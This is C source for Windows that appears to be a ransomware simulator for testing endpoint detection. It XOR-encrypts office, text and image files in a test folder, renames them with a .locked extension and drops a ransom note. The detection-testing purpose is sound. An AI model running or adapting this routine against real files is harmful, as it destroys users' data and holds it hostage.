#include <windows.h>
#include <stdio.h>
#include <string.h>

// Simulated Ransomware:
// Searches directory C:\Elastic_Testing\
// Encrypts files (.xlsx, .docx, .txt, .jpg) via XOR
// Appends .locked extension
// Leaves README_RESTORE_FILES.txt

void encrypt_file(const char* filepath) {
    HANDLE hFile = CreateFileA(filepath, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return;

    DWORD size = GetFileSize(hFile, NULL);
    if (size == 0 || size > 10 * 1024 * 1024) {
        CloseHandle(hFile);
        return;
    }

    BYTE* buffer = (BYTE*)malloc(size);
    if (!buffer) {
        CloseHandle(hFile);
        return;
    }

    DWORD bytes_read = 0;
    ReadFile(hFile, buffer, size, &bytes_read, NULL);

    // Simple XOR encryption
    for (DWORD i = 0; i < bytes_read; i++) {
        buffer[i] ^= 0x5A;
    }

    SetFilePointer(hFile, 0, NULL, FILE_BEGIN);
    DWORD bytes_written = 0;
    WriteFile(hFile, buffer, bytes_read, &bytes_written, NULL);
    CloseHandle(hFile);
    free(buffer);

    // Rename to .locked
    char new_path[MAX_PATH];
    snprintf(new_path, sizeof(new_path), "%s.locked", filepath);
    MoveFileA(filepath, new_path);
    printf("[!] Encrypted & Renamed: %s -> %s\n", filepath, new_path);
}

int main() {
    printf("[*] TC06: In-Memory Ransomware Activity Simulator\n");

    const char target_dir[] = "C:\\Elastic_Testing";
    char search_pattern[MAX_PATH];
    snprintf(search_pattern, sizeof(search_pattern), "%s\\*.*", target_dir);

    WIN32_FIND_DATAA fd;
    HANDLE hFind = FindFirstFileA(search_pattern, &fd);

    if (hFind != INVALID_HANDLE_VALUE) {
        do {
            if (!(fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY)) {
                const char* ext = strrchr(fd.cFileName, '.');
                if (ext && (
                    _stricmp(ext, ".xlsx") == 0 ||
                    _stricmp(ext, ".docx") == 0 ||
                    _stricmp(ext, ".txt") == 0 ||
                    _stricmp(ext, ".jpg") == 0
                )) {
                    if (strstr(fd.cFileName, "README") == NULL && strstr(fd.cFileName, ".locked") == NULL) {
                        char full_path[MAX_PATH];
                        snprintf(full_path, sizeof(full_path), "%s\\%s", target_dir, fd.cFileName);
                        encrypt_file(full_path);
                    }
                }
            }
        } while (FindNextFileA(hFind, &fd));
        FindClose(hFind);
    }

    // Drop Ransom Note
    char note_path[MAX_PATH];
    snprintf(note_path, sizeof(note_path), "%s\\README_RESTORE_FILES.txt", target_dir);
    HANDLE hNote = CreateFileA(note_path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hNote != INVALID_HANDLE_VALUE) {
        const char note[] = "YOUR FILES ARE ENCRYPTED BY ACADEMIC RANSOMWARE SIMULATOR.\nDO NOT PANIC. RESTORE VIA XOR 0x5A.\n";
        DWORD written = 0;
        WriteFile(hNote, note, sizeof(note) - 1, &written, NULL);
        CloseHandle(hNote);
        printf("[+] Dropped ransom note at %s\n", note_path);
    }

    Sleep(3000);
    return 0;
}
